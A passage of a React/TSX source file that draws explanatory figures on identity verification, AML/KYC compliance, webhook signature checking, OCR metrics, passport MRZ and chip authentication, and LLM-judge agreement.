          {part}
        </span>
      ) : (
        <span key={i}>{part}</span>
      )
    );
  return (
    <Frame kicker="Before logs and LLM prompts" title="Typed placeholders keep the text readable">
      <div style={{ display: "grid", gridTemplateColumns: "1fr 40px 1fr", fontFamily: mono, alignItems: "center" }}>
        {rows.map(([input, output, kind], i) => (
          <div key={i} style={{ display: "contents" }}>
            <div style={{ fontSize: 21, color: color.muted, padding: "17px 0", borderTop: `1px solid ${color.line}` }}>{input}</div>
            <div style={{ fontSize: 24, color: color.faint, borderTop: `1px solid ${color.line}`, padding: "15px 0", textAlign: "center" }}>→</div>
            <div
              style={{
                fontSize: kind === "kept" ? 20 : 21,
                color: kind === "kept" ? color.faint : color.ink,
                fontFamily: kind === "kept" ? sans : mono,
                padding: "17px 0",
                borderTop: `1px solid ${color.line}`,
              }}
            >
              {kind === "kept" ? output : mark(output)}
            </div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* 15. LLM judge agreement ---------------------------------------------------------------------------------- */
export function FigJudgeKappa() {
  const bar = (y: number, label: string, raw: number, kappa: number) => (
    <g>
      <text x={0} y={y - 16} fill={color.ink} fontSize={25} fontFamily={sans}>
        {label}
      </text>
      <rect x={0} y={y} width={raw * 500} height={30} rx={4} fill={color.faint} />
      <text x={raw * 500 + 12} y={y + 24} fill={color.muted} fontSize={22} fontFamily={mono}>{`agreement ${raw.toFixed(2)}`}</text>
      <rect x={0} y={y + 40} width={Math.max(kappa * 500, 4)} height={30} rx={4} fill={kappa ? color.accent : color.warm} />
      <text
        x={Math.max(kappa * 500, 4) + 12}
        y={y + 64}
        fill={kappa ? color.accent : color.warm}
        fontSize={22}
        fontFamily={mono}
      >{`kappa ${kappa.toFixed(2)}`}</text>
    </g>
  );
  const cell = (x: number, y: number, n: number, good: boolean) => (
    <g>
      <rect x={x} y={y} width={150} height={110} rx={10} fill={good ? color.accentDim : color.warmDim} />
      <text x={x + 75} y={y + 70} fill={good ? color.accent : color.warm} fontSize={44} fontFamily={mono} textAnchor="middle">
        {n}
      </text>
    </g>
  );
  return (
    <Frame kicker="LLM-as-judge vs human grades · 100 answers, 90 pass" title="90% agreement can mean the judge is useless">
      <svg width={1456} height={560} viewBox="0 0 1456 560">
        {bar(60, "Judge that passes everything", 0.9, 0)}
        {bar(230, "Judge with 94 of 100 right", 0.94, 0.69)}
        <text x={0} y={410} fill={color.muted} fontSize={22} fontFamily={sans}>
          Cohen's kappa removes the agreement you'd get by chance.
        </text>
        <text x={0} y={446} fill={color.muted} fontSize={22} fontFamily={sans}>
          0 = chance level, 1 = perfect.
        </text>
        <text x={1110} y={30} fill={color.ink} fontSize={24} fontFamily={sans} textAnchor="middle">
          The 0.69 judge's mistakes
        </text>
        <text x={1110} y={70} fill={color.muted} fontSize={20} fontFamily={mono} textAnchor="middle">
          judge: pass · fail
        </text>
        <text x={940} y={155} fill={color.muted} fontSize={20} fontFamily={mono} textAnchor="end">
          human pass
        </text>
        <text x={940} y={275} fill={color.muted} fontSize={20} fontFamily={mono} textAnchor="end">
          human fail
        </text>
        {cell(960, 90, 86, true)}
        {cell(1120, 90, 4, false)}
        {cell(960, 210, 2, false)}
        {cell(1120, 210, 8, true)}
        <text x={960} y={370} fill={color.warm} fontSize={21} fontFamily={sans}>
          2 of 10 real failures missed
        </text>
        <text x={960} y={402} fill={color.muted} fontSize={21} fontFamily={sans}>
          4 good answers flagged for review
        </text>
      </svg>
    </Frame>
  );
}

/* 16. Active liveness challenge-response ------------------------------------------------------------- */
export function FigActiveLiveness() {
  const rows: [string, string, string, boolean][] = [
    ["Live person", "turn left → look up → blink, ~1 s apart", "pass", true],
    ["Same request sent again", "nonce already used", "replay rejected", false],
    ["Pre-recorded video", "look up → turn left → blink", "wrong order", false],
    ["Synthetic stream", "all three actions within 150 ms", "faster than a person", false],
    ["Answer after 40 s", "challenge issued 40 s ago", "expired", false],
  ];
  return (
    <Frame
      kicker="Active liveness · challenge: turn left → look up → blink + one-time nonce"
      title="A random challenge stops replays, not a library of clips"
    >
      <div style={{ display: "grid", gridTemplateColumns: "330px 1fr 300px", fontFamily: sans }}>
        {rows.map(([who, what, verdict, ok]) => (
          <div key={who} style={{ display: "contents" }}>
            <div style={{ fontSize: 27, color: color.ink, padding: "18px 0", borderTop: `1px solid ${color.line}` }}>{who}</div>
            <div style={{ fontSize: 22, color: color.muted, fontFamily: mono, padding: "22px 0", borderTop: `1px solid ${color.line}` }}>{what}</div>
            <div
              style={{
                fontSize: 26,
                color: ok ? color.accent : color.warm,
                padding: "18px 0",
                borderTop: `1px solid ${color.line}`,
                textAlign: "right",
              }}
            >
              {ok ? "✓ " : "✗ "}
              {verdict}
            </div>
          </div>
        ))}
      </div>
      <div style={{ marginTop: 26, fontSize: 24, fontFamily: sans, color: color.ink }}>
        But 3 of 4 actions in order is only <span style={{ fontFamily: mono, color: color.warm }}>24</span> possible sequences: pair it with passive
        and injection checks.
      </div>
    </Frame>
  );
}

/* 17. AML structuring ------------------------------------------------------------------------------------ */
export function FigAmlStructuring() {
  const T = 10000;
  const y = (amt: number) => 330 - (amt / 16000) * 300;
  const panel = (x0: number, title: string, deps: [number, number][], flagged: string, tone: string) => (
    <g>
      <text x={x0} y={20} fill={tone} fontSize={26} fontFamily={sans}>
        {title}
      </text>
      <line x1={x0} x2={x0 + 400} y1={y(T)} y2={y(T)} stroke={color.ink} strokeWidth={2} strokeDasharray="8 8" />
      <line x1={x0} x2={x0 + 400} y1={330} y2={330} stroke={color.line} strokeWidth={2} />
      {deps.map(([day, amt], i) => (
        <g key={i}>
          <rect x={x0 + 10 + day * 12 + i * 50} y={y(amt)} width={26} height={330 - y(amt)} rx={4} fill={amt >= T ? color.faint : tone} />
          <text x={x0 + 23 + day * 12 + i * 50} y={360} fill={color.muted} fontSize={16} fontFamily={mono} textAnchor="middle">{`day ${day}`}</text>
        </g>
      ))}
      <text x={x0} y={410} fill={tone} fontSize={22} fontFamily={sans}>
        {flagged}
      </text>
    </g>
  );
  return (
    <Frame
      kicker="AML transaction monitoring · cash deposits vs a $10,000 reporting threshold"
      title="Structuring: deposits that stay just under the line"
    >
      <svg width={1456} height={560} viewBox="0 0 1456 560">
        {panel(
          0,
          "Customer A",
          [
            [0, 9500],
            [2, 9800],
            [5, 9200],
          ],
          "Alert: 3 in 5 days, $28,500",
          color.warm
        )}
        {panel(
          500,
          "Customer B",
          [
            [0, 9500],
            [10, 9800],
            [20, 9200],
          ],
          "No alert: spread over 20 days",
          color.accent
        )}
        {panel(
          1000,
          "Customer C",
          [
            [0, 12000],
            [1, 15000],
          ],
          "No alert: reported anyway",
          color.muted
        )}
        <text x={0} y={480} fill={color.ink} fontSize={22} fontFamily={sans}>
          Dashed line: the reporting threshold. The rule looks for 3+ cash deposits at 80–100% of it within 7 days.
        </text>
        <text x={0} y={520} fill={color.faint} fontSize={20} fontFamily={sans}>
          KYC knows who the customer is; monitoring like this is the rest of AML.
        </text>
      </svg>
    </Frame>
  );
}

/* 18. KYB ownership chain ----------------------------------------------------------------------------- */
export function FigKybOwnership() {
  const node = (x: number, y: number, label: string, kind: "company" | "person", note?: string, hot?: boolean) => (
    <g>
      <rect
        x={x - 110}
        y={y - 34}
        width={220}
        height={68}
        rx={kind === "company" ? 8 : 34}
        fill={hot ? color.warmDim : color.surface}
        stroke={hot ? color.warm : kind === "company" ? color.line : color.accent}
        strokeWidth={2}
      />
      <text x={x} y={y + 9} fill={color.ink} fontSize={25} fontFamily={sans} textAnchor="middle">
        {label}
      </text>
      {note && (
        <text x={x} y={y + 64} fill={hot ? color.warm : color.accent} fontSize={22} fontFamily={mono} textAnchor="middle">
          {note}
        </text>
      )}
    </g>
  );
  const edge = (x1: number, y1: number, x2: number, y2: number, pct: string) => (
    <g>
      <line x1={x1} y1={y1} x2={x2} y2={y2} stroke={color.faint} strokeWidth={2} />
      <text x={(x1 + x2) / 2 + 10} y={(y1 + y2) / 2} fill={color.muted} fontSize={21} fontFamily={mono}>
        {pct}
      </text>
    </g>
  );
  return (
    <Frame kicker="KYB · ultimate beneficial owners" title="15% on the register, 36% through the chain">
      <svg width={1456} height={560} viewBox="0 0 1456 560">
        {edge(700, 74, 330, 166, "60%")}
        {edge(700, 74, 1140, 166, "25%")}
        {edge(760, 74, 900, 446, "")}
        <text x={796} y={170} fill={color.muted} fontSize={21} fontFamily={mono}>
          15% direct
        </text>
        {edge(330, 234, 150, 316, "50%")}
        {edge(330, 234, 520, 316, "50%")}
        {edge(520, 384, 300, 446, "30%")}
        {edge(560, 384, 820, 446, "70%")}
        {node(700, 40, "Target Ltd", "company")}
        {node(330, 200, "Holding A", "company")}
        {node(1140, 200, "Bilal", "person", "25%: a UBO in the US, not UK/EU")}
        {node(150, 350, "Omar", "person", "30%")}
        {node(520, 350, "Holding B", "company")}
        {node(300, 480, "Zainab", "person", "9%")}
        {node(900, 480, "Sara", "person", "", true)}
        <text x={1030} y={472} fill={color.warm} fontSize={24} fontFamily={mono}>
          15% + 60%×50%×70%
        </text>
        <text x={1030} y={506} fill={color.warm} fontSize={24} fontFamily={mono}>
          = 36%, the largest owner
        </text>
      </svg>
    </Frame>
  );
}

/* 19. KYC selfie match ------------------------------------------------------------------------------------ */
export function FigKycSelfieMatch() {
  const steps = ["Face found", "Face size", "Sharpness", "Brightness", "Similarity ≥ 0.80"];
  const outcomes: [string, string, string][] = [
    ["Same person", "similarity 0.951", "match"],
    ["Different person", "similarity −0.02", "human review"],
    ["Blurry selfie", "fails sharpness", "retry: “hold still”"],
    ["Face too small", "fails face size", "retry: “move closer”"],
  ];
  return (
    <Frame kicker="KYC selfie vs ID photo" title="Check the photo first, then compare the faces">
      <div style={{ display: "flex", alignItems: "center", gap: 14, fontFamily: sans }}>
        {steps.map((st, i) => (
          <div key={st} style={{ display: "flex", alignItems: "center", gap: 14 }}>
            <div
              style={{
                padding: "18px 22px",
                border: `1px solid ${i === 4 ? color.accent : color.line}`,
                borderRadius: 12,
                background: color.surface,
                fontSize: 24,
                color: color.ink,
              }}
            >
              {st}
            </div>
            {i < steps.length - 1 && <div style={{ fontSize: 30, color: color.faint }}>→</div>}
          </div>
        ))}
      </div>
      <div style={{ marginTop: 16, fontSize: 21, color: color.muted, fontFamily: sans }}>
        Quality gates (first four) send the user back with a reason; only good images reach the comparison.
      </div>
      <div style={{ marginTop: 30, display: "grid", gridTemplateColumns: "320px 320px 1fr", fontFamily: sans }}>
        {outcomes.map(([who, why, out]) => (
          <div key={who} style={{ display: "contents" }}>
            <div style={{ fontSize: 26, color: color.ink, padding: "16px 0", borderTop: `1px solid ${color.line}` }}>{who}</div>
            <div style={{ fontSize: 22, color: color.muted, fontFamily: mono, padding: "19px 0", borderTop: `1px solid ${color.line}` }}>{why}</div>
            <div
              style={{
                fontSize: 26,
                color: out === "match" ? color.accent : out.startsWith("retry") ? color.ink : color.warm,
                padding: "16px 0",
                borderTop: `1px solid ${color.line}`,
              }}
            >
              {out}
            </div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* 20. CDD vs EDD ----------------------------------------------------------------------------------------- */
export function FigCddEdd() {
  const rows: [string, string, string, string][] = [
    ["Local salary account, branch", "0", "SDD", "no risk factors"],
    ["Remote, international transfers", "30", "CDD", "country +10 · transfers +15 · remote +5"],
    ["Crypto, high-risk country", "70", "EDD", "4 factors · source of funds missing"],
    ["Foreign minister's relative", "0", "EDD", "foreign PEP: mandatory, whatever the score"],
    ["Domestic official", "20", "CDD", "domestic PEP is a factor, not automatic"],
    ["Confirmed sanctions match", "–", "stop", "do not onboard; escalate"],
  ];
  const tone = (l: string) => (l === "SDD" ? color.accent : l === "CDD" ? color.ink : color.warm);
  return (
    <Frame kicker="Risk-based due diligence · SDD under 6 · CDD 6–39 · EDD 40+" title="The score picks the level; some facts override it">
      <div style={{ display: "grid", gridTemplateColumns: "460px 90px 110px 1fr", fontFamily: sans }}>
        {rows.map(([who, score, level, why]) => (
          <div key={who} style={{ display: "contents" }}>
            <div style={{ fontSize: 25, color: color.ink, padding: "15px 0", borderTop: `1px solid ${color.line}` }}>{who}</div>
            <div style={{ fontSize: 24, color: color.muted, fontFamily: mono, padding: "16px 0", borderTop: `1px solid ${color.line}` }}>{score}</div>
            <div style={{ fontSize: 25, color: tone(level), fontFamily: mono, padding: "15px 0", borderTop: `1px solid ${color.line}` }}>{level}</div>
            <div style={{ fontSize: 22, color: color.muted, padding: "17px 0", borderTop: `1px solid ${color.line}` }}>{why}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* 21. Voice agent tool calls ------------------------------------------------------------------------------ */
export function FigVoiceToolCalls() {
  const ms = (t: number) => 260 + t * 0.26; // 1 ms = 0.26 px, 0–4000 ms
  const lane = (y: number, label: string, children: ReactNode) => (
    <g>
      <text x={240} y={y + 30} fill={color.ink} fontSize={23} fontFamily={sans} textAnchor="end">
        {label}
      </text>
      {children}
    </g>
  );
  return (
    <Frame kicker="Voice agent tool calls · 1.5 s budget per turn" title="Never leave the caller in silence">
      <svg width={1456} height={560} viewBox="0 0 1456 560">
        <line x1={ms(1500)} x2={ms(1500)} y1={20} y2={420} stroke={color.warm} strokeWidth={3} strokeDasharray="8 8" />
        <text x={ms(1500) + 10} y={36} fill={color.warm} fontSize={20} fontFamily={sans}>
          budget
        </text>
        {lane(
          70,
          "Fast tool (50 ms)",
          <>
            <rect x={ms(0)} y={70} width={50 * 0.26 + 6} height={44} rx={6} fill={color.accent} />
            <text x={ms(60) + 16} y={100} fill={color.ink} fontSize={21} fontFamily={sans}>
              answer in the same turn
            </text>
          </>
        )}
        {lane(
          170,
          "Slow tool (3 s)",
          <>
            <rect x={ms(0)} y={170} width={3000 * 0.26} height={44} rx={6} fill={color.surface} stroke={color.line} />
            <rect x={ms(1500) - 4} y={166} width={8} height={52} rx={2} fill={color.warm} />
            <text x={ms(1500) + 16} y={200} fill={color.ink} fontSize={20} fontFamily={sans}>
              holding line at 1.5 s
            </text>
            <text x={ms(3000) + 12} y={200} fill={color.accent} fontSize={20} fontFamily={sans}>
              result next turn
            </text>
          </>
        )}
        {lane(
          270,
          "Retry, same call ID",
          <>
            <rect x={ms(1800)} y={270} width={120} height={44} rx={6} fill={color.surface} stroke={color.line} />
            <text x={ms(1800) + 140} y={300} fill={color.ink} fontSize={20} fontFamily={sans}>
              "still checking": no second booking
            </text>
          </>
        )}
        {lane(
          370,
          "Bad signature",
          <>
            <rect x={ms(0)} y={370} width={40} height={44} rx={6} fill={color.warmDim} stroke={color.warm} />
            <text x={ms(0) + 60} y={400} fill={color.warm} fontSize={20} fontFamily={sans}>
              rejected before any tool runs
            </text>
          </>
        )}
        {[0, 1000, 2000, 3000, 4000].map((t) => (
          <text key={t} x={ms(t)} y={470} fill={color.faint} fontSize={20} fontFamily={mono} textAnchor="middle">
            {t / 1000} s
          </text>
        ))}
        <text x={260} y={530} fill={color.muted} fontSize={21} fontFamily={sans}>
          Tested: holding line returned at 1,501 ms; the booking ran once across three requests.
        </text>
      </svg>
    </Frame>
  );
}

/* 22. OCR metrics -------------------------------------------------------------------------------------------- */
export function FigOcrMetrics() {
  const bar = (y: number, label: string, value: number, text: string, tone: string, note: string) => (
    <g>
      <text x={0} y={y + 28} fill={color.ink} fontSize={25} fontFamily={sans}>
        {label}
      </text>
      <rect x={330} y={y} width={value * 700} height={40} rx={6} fill={tone} />
      <text x={330 + value * 700 + 14} y={y + 29} fill={tone} fontSize={25} fontFamily={mono}>
        {text}
      </text>
      <text x={330} y={y + 70} fill={color.muted} fontSize={19} fontFamily={sans}>
        {note}
      </text>
    </g>
  );
  return (
    <Frame kicker="One passport read, two misread characters (I→1, 0→O)" title="Same read, three very different scores">
      <svg width={1456} height={560} viewBox="0 0 1456 560">
        {bar(10, "Character error rate", 0.05, "5%", color.accent, "2 wrong characters out of 40: looks excellent")}
        {bar(120, "Word error rate", 0.4, "40%", color.warm, "2 wrong words out of 5: looks terrible")}
        {bar(230, "Field accuracy", 0.8, "80%", color.ink, "4 of 5 fields right, but the wrong one is the document number")}
        <line x1={0} x2={1400} y1={350} y2={350} stroke={color.line} />
        <text x={0} y={400} fill={color.ink} fontSize={24} fontFamily={sans}>
          Normalise first: "Anna Maria" vs "ANNA MARIA" with a double space (case and spacing only)
        </text>
        <text x={0} y={442} fill={color.warm} fontSize={24} fontFamily={mono}>
          unnormalised CER 80%
        </text>
        <text x={360} y={442} fill={color.accent} fontSize={24} fontFamily={mono}>
          normalised CER 0%
        </text>
        <text x={0} y={496} fill={color.muted} fontSize={21} fontFamily={sans}>
          Urdu digits need explicit mapping: NFKC leaves "۳۵۲۰۲" ≠ "35202" (CER 100%).
        </text>
      </svg>
    </Frame>
  );
}

/* 23. MRZ fields ---------------------------------------------------------------------------------------------- */
export function FigMrzFields() {
  const CW = 30; // px per character at fontSize 50 mono
  const line = (y: number, segs: [string, string, string][]) => {
    let x = 0;
    return segs.map(([text, label, tone], i) => {
      const left = x;
      x += text.length * CW;
      return (
        <div key={y + "-" + i} style={{ position: "absolute", left, top: y, width: text.length * CW }}>
          <div style={{ fontFamily: mono, fontSize: 50, color: tone, letterSpacing: 0, width: text.length * CW, whiteSpace: "pre" }}>{text}</div>
          <div style={{ height: 4, margin: "4px 3px 0", background: tone, opacity: 0.8 }} />
          <div style={{ fontFamily: sans, fontSize: 18, color: color.muted, marginTop: 8, textAlign: "center", whiteSpace: "nowrap" }}>{label}</div>
        </div>
      );
    });
  };
  const A = color.accent,
    I = color.ink,
    W = color.warm,
    F = color.faint;
  return (
    <Frame kicker="ICAO 9303 TD3 specimen · 2 lines × 44 characters" title="Every passport MRZ field sits at a fixed position">
      <div style={{ position: "relative", height: 560, marginLeft: 40 }}>
        {line(10, [
          ["P<", "type", I],
          ["UTO", "issuer", A],
          ["ERIKSSON", "surname", I],
          ["<<", "", F],
          ["ANNA<MARIA", "given names", A],
          ["<".repeat(19), "filler", F],
        ])}
        {line(190, [
          ["L898902C3", "document no.", I],
          ["6", "✓", W],
          ["UTO", "nation", A],
          ["740812", "birth", I],
          ["2", "✓", W],
          ["F", "sex", A],
          ["120415", "expiry", I],
          ["9", "✓", W],
          ["ZE184226B<<<<<", "optional data", A],
          ["1", "✓", W],
          ["0", "all", W],
        ])}
        <div style={{ position: "absolute", top: 400, fontFamily: sans, fontSize: 25, color: color.ink }}>
          <span style={{ color: W }}>Orange</span> digits are check digits; the last one covers the document number, dates and optional data together.
        </div>
        <div style={{ position: "absolute", top: 450, fontFamily: sans, fontSize: 25, color: color.muted }}>
          Tested: both ICAO specimens pass every check; one misread (74O812) fails its own check and the composite.
        </div>
      </div>
    </Frame>
  );
}

/* 24. Webhook signatures ------------------------------------------------------------------------------------- */
export function FigWebhookSignatures() {
  const rows: [string, boolean, string][] = [
    ["Signed with the current secret", true, "accepted"],
    ["Signed with the old secret, during rotation", true, "accepted: both secrets configured"],
    ["Same request replayed 10 minutes later", false, "timestamp outside 300 s window"],
    ["Amount changed in transit", false, "signature mismatch"],
    ["Timestamp forged to look fresh", false, "signature mismatch: it covers the timestamp"],
    ["Body re-serialised, 10.50 → 10.5", false, "signature mismatch: verify the raw bytes"],
  ];
  return (
    <Frame kicker="HMAC-SHA256 over “timestamp.raw body” · 5-minute window" title="What a correct webhook verifier accepts">
      <div style={{ display: "grid", gridTemplateColumns: "640px 70px 1fr", fontFamily: sans }}>
        {rows.map(([req, ok, why]) => (
          <div key={req} style={{ display: "contents" }}>
            <div style={{ fontSize: 27, color: color.ink, padding: "17px 0", borderTop: `1px solid ${color.line}` }}>{req}</div>
            <div style={{ fontSize: 34, padding: "12px 0", borderTop: `1px solid ${color.line}` }}>{ok ? <Tick /> : <Cross />}</div>
            <div style={{ fontSize: 23, color: ok ? color.accent : color.warm, padding: "19px 0", borderTop: `1px solid ${color.line}` }}>{why}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* 25. Partial JSON --------------------------------------------------------------------------------------------- */
export function FigPartialJson() {
  const rows: [string, string, string][] = [
    ["15", '{"title":"Refun', '{ title: "Refun" }'],
    ["30", '…"Refund policy","step', '{ title: "Refund policy" }'],
    ["60", '…["Open the order","Choose \\', '{ title, steps: ["Open the order", "Choose "] }'],
    ["119", '…"eligible":true,"notes":null}', "{ title, steps (2), days: 14, eligible: true, notes: null }"],
  ];
  return (
    <Frame kicker="Streaming structured output · 119-character response" title="Usable JSON at every point in the stream">
      <div style={{ display: "grid", gridTemplateColumns: "110px 560px 1fr", fontFamily: mono }}>
        <div style={{ fontFamily: sans, fontSize: 21, color: color.muted, paddingBottom: 12 }}>chars</div>
        <div style={{ fontFamily: sans, fontSize: 21, color: color.muted, paddingBottom: 12 }}>stream so far (invalid JSON)</div>
        <div style={{ fontFamily: sans, fontSize: 21, color: color.accent, paddingBottom: 12 }}>parsePartialJson returns</div>
        {rows.map(([n, raw, out]) => (
          <div key={n} style={{ display: "contents" }}>
            <div style={{ fontSize: 26, color: color.muted, padding: "22px 0", borderTop: `1px solid ${color.line}` }}>{n}</div>
            <div style={{ fontSize: 24, color: color.warm, padding: "23px 0", borderTop: `1px solid ${color.line}` }}>{raw}</div>
            <div style={{ fontSize: 24, color: color.ink, padding: "23px 16px", borderTop: `1px solid ${color.line}`, background: color.accentDim }}>
              {out}
            </div>
          </div>
        ))}
      </div>
      <div style={{ marginTop: 34, fontFamily: sans, fontSize: 24, color: color.muted }}>
        Tested: all 119 prefixes parse, and no key ever disappears once it has appeared.
      </div>
    </Frame>
  );
}

/* 26. Passport BAC keys ------------------------------------------------------------------------------------- */
export function FigPassportBacKeys() {
  const box = (label: string, value: string, tone: string) => (
    <div style={{ border: `1px solid ${color.line}`, borderRadius: 10, padding: "14px 20px", background: color.surface }}>
      <div style={{ fontFamily: sans, fontSize: 19, color: color.muted }}>{label}</div>
      <div style={{ fontFamily: mono, fontSize: 27, color: tone, marginTop: 6 }}>{value}</div>
    </div>
  );
  const arrow = (text: string) => <div style={{ fontFamily: sans, fontSize: 19, color: color.faint, padding: "6px 0 6px 24px" }}>↓ {text}</div>;
  return (
    <Frame kicker="Basic Access Control · ICAO Doc 9303 Part 11 worked example" title="From three MRZ fields to the keys that unlock the chip">
      <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 40 }}>
        <div>
          {box("Document no. + check · birth date + check · expiry + check", "L898902C<3 6908061 9406236", color.ink)}
          {arrow("SHA-1, first 16 bytes")}
          {box("K_seed", "239AB9CB282DAF66231DC5A4DF6BFBAE", color.ink)}
          {arrow("SHA-1(K_seed ‖ counter), 16 bytes, odd parity")}
          <div style={{ display: "grid", gridTemplateColumns: "1fr", gap: 12 }}>
            {box("K_enc (counter 1)", "AB94FDECF2674FDFB9B391F85D7F76F2", color.accent)}
            {box("K_mac (counter 2)", "7962D9ECE03D1ACD4C76089DCE131543", color.accent)}
          </div>
        </div>
        <div style={{ fontFamily: sans, fontSize: 24, color: color.ink, lineHeight: 1.45 }}>
          <div style={{ color: color.accent, fontSize: 22, marginBottom: 10 }}>Matches ICAO's test values byte for byte</div>
          <div>The reader proves it holds the keys with EXTERNAL AUTHENTICATE; the keys are never sent.</div>
          <div style={{ marginTop: 22, color: color.warm }}>One misread character, C → O:</div>
          <div style={{ fontFamily: mono, fontSize: 24, color: color.warm, marginTop: 6 }}>K_enc E6A410DA4F438AFD…</div>
          <div style={{ marginTop: 10, color: color.muted, fontSize: 22 }}>
            Completely different key: the chip refuses, with no hint which field was wrong.
          </div>
        </div>
      </div>
    </Frame>
  );
}

/* 27. Similarity metrics ------------------------------------------------------------------------------------ */
export function FigSimilarityMetrics() {
  const bar = (y: number, label: string, value: number, tone: string) => (
    <g>
      <text x={0} y={y + 28} fill={color.ink} fontSize={24} fontFamily={sans}>
        {label}
      </text>
      <rect x={300} y={y} width={value * 700} height={40} rx={6} fill={tone} />
      <text x={300 + value * 700 + 14} y={y + 29} fill={tone} fontSize={24} fontFamily={mono}>
        {Math.round(value * 10)} of 10
      </text>
    </g>
  );
  return (
    <Frame kicker="10,000 vectors · 384 dimensions · overlap with cosine's top 10" title="Metrics only agree once vectors are normalised">
      <svg width={1456} height={560} viewBox="0 0 1456 560">
        <text x={0} y={20} fill={color.muted} fontSize={21} fontFamily={sans}>
          Unnormalised vectors (lengths vary 6×)
        </text>
        {bar(40, "Dot product", 0.5, color.warm)}
        {bar(100, "Euclidean distance", 0.1, color.warm)}
        <text x={0} y={210} fill={color.muted} fontSize={21} fontFamily={sans}>
          Normalised to length 1
        </text>
        {bar(230, "Dot product", 1, color.accent)}
        {bar(290, "Euclidean distance", 1, color.accent)}
        <line x1={0} x2={1400} y1={370} y2={370} stroke={color.line} />
        <text x={0} y={415} fill={color.ink} fontSize={23} fontFamily={sans}>
          Dot product favours long vectors: its top 10 average length 53.7, against 34.1 for all vectors.
        </text>
        <text x={0} y={460} fill={color.muted} fontSize={22} fontFamily={mono}>
          On unit vectors: ‖a − b‖² = 2 − 2·cos(a, b) (max error 1.3e-15)
        </text>
      </svg>
    </Frame>
  );
}

/* 28. Passive authentication ------------------------------------------------------------------------------ */
export function FigPassiveAuth() {
  const rows: [string, string, boolean][] = [
    ["Genuine passport", "all four checks pass", true],
    ["Name edited in DG1", "DG1 hash", false],
    ["…and the hash list rewritten", "messageDigest", false],
    ["…and the signed attributes rebuilt", "SOD signature", false],
    ["…and signed with a self-made DS certificate", "DS certificate chain", false],
    ["Genuine, but signature checked over the [0] tag", "SOD signature", false],
  ];
  return (
    <Frame kicker="Passive authentication · tested on a synthetic passport" title="Every forgery step is caught by a different check">
      <div style={{ display: "grid", gridTemplateColumns: "1fr 420px", fontFamily: sans }}>
        <div style={{ fontSize: 21, color: color.muted, paddingBottom: 12 }}>What the chip data looks like</div>
        <div style={{ fontSize: 21, color: color.muted, paddingBottom: 12 }}>Check that fails</div>
        {rows.map(([what, check, ok]) => (
          <div key={what} style={{ display: "contents" }}>
            <div style={{ fontSize: 28, color: color.ink, padding: "17px 0", borderTop: `1px solid ${color.line}` }}>{what}</div>
            <div
              style={{
                fontFamily: mono,
                fontSize: 25,
                color: ok ? color.accent : color.warm,
                padding: "19px 16px",
                borderTop: `1px solid ${color.line}`,
                background: ok ? color.accentDim : "transparent",
              }}
            >
              {ok ? "✓ " : "✗ "}
              {check}
            </div>
          </div>
        ))}
      </div>
      <div style={{ marginTop: 28, fontFamily: sans, fontSize: 23, color: color.muted }}>
        The last row is a verifier bug: the signature covers the attributes re-tagged as a SET (0x31), not as stored (0xA0).
      </div>
    </Frame>
  );
}

/* 29. Vapi HMAC -------------------------------------------------------------------------------------------- */
export function FigVapiHmac() {
  const line = (label: string, text: string, tone: string) => (
    <div style={{ marginTop: 14 }}>
      <div style={{ fontFamily: sans, fontSize: 20, color: color.muted }}>{label}</div>
      <div style={{ fontFamily: mono, fontSize: 23, color: tone, marginTop: 6 }}>{text}</div>
    </div>
  );
  const rows: [string, boolean][] = [
    ["Valid signature, timestamp in seconds or ms", true],
    ["One byte of the body changed", false],
    ["Body re-serialised with JSON.stringify", false],
    ["Timestamp 6 minutes old (replay)", false],
    ["Missing or wrong-length signature", false],
  ];
  return (
    <Frame kicker="Vapi webhooks · HMAC-SHA256 over {timestamp}.{body}" title="Sign the raw bytes: parsed-then-stringified JSON fails">
      <div style={{ display: "grid", gridTemplateColumns: "1.15fr 1fr", gap: 48 }}>
        <div>
          {line("Raw body Vapi signed", '"cost":0.10,"summary":"Caf\\u00e9 …"', color.accent)}
          {line("JSON.stringify(JSON.parse(body))", '"cost":0.1,"summary":"Café …"', color.warm)}
          <div style={{ marginTop: 26, fontFamily: sans, fontSize: 23, color: color.ink, lineHeight: 1.45 }}>
            Same data, different bytes, so a different HMAC. Keep the raw buffer with <span style={{ fontFamily: mono }}>express.raw()</span> or a{" "}
            <span style={{ fontFamily: mono }}>verify</span> hook.
          </div>
        </div>
        <div style={{ fontFamily: sans }}>
          {rows.map(([what, ok]) => (
            <div
              key={what}
              style={{ display: "flex", gap: 14, fontSize: 25, color: color.ink, padding: "15px 0", borderTop: `1px solid ${color.line}` }}
            >
              <span style={{ color: ok ? color.accent : color.warm, fontWeight: 700 }}>{ok ? "✓" : "✗"}</span>
              {what}
            </div>
          ))}
          <div style={{ marginTop: 14, fontSize: 21, color: color.muted }}>7 of 7 tests pass, all checks constant-time.</div>
        </div>
      </div>
    </Frame>
  );
}

/* 30. Document approval ------------------------------------------------------------------------------------ */
export function FigApprovalFlow() {
  const rows: [string, string, string][] = [
    ["Sara submits rev-2", "in review · step 1 of 2", "rev-1"],
    ["Engineering approves step 1", "in review · step 2 of 2", "rev-1"],
    ["Maintenance approves step 2", "approved", "rev-2"],
  ];
  const refused: [string, string][] = [
    ["Sara approves her own revision", "403"],
    ["Maintenance decides step 1", "403"],
    ["Step 2 decided before step 1", "409"],
    ["Decision with a stale version", "409"],
    ["50 approvers race on one step", "1 × 200, 49 × 409"],
  ];
  return (
    <Frame kicker="Multi-step approval · Go · 5 tests, race detector on" title="The old revision stays effective until the last step approves">
      <div style={{ display: "grid", gridTemplateColumns: "1.25fr 1fr", gap: 48, fontFamily: sans }}>
        <div style={{ display: "grid", gridTemplateColumns: "1fr 250px 120px" }}>
          <div style={{ fontSize: 20, color: color.muted, paddingBottom: 10 }}>Event</div>
          <div style={{ fontSize: 20, color: color.muted, paddingBottom: 10 }}>Review</div>
          <div style={{ fontSize: 20, color: color.accent, paddingBottom: 10 }}>Readers get</div>
          {rows.map(([e, r, eff]) => (
            <div key={e} style={{ display: "contents" }}>
              <div style={{ fontSize: 25, color: color.ink, padding: "16px 0", borderTop: `1px solid ${color.line}` }}>{e}</div>
              <div style={{ fontSize: 22, color: color.muted, padding: "18px 0", borderTop: `1px solid ${color.line}` }}>{r}</div>
              <div
                style={{
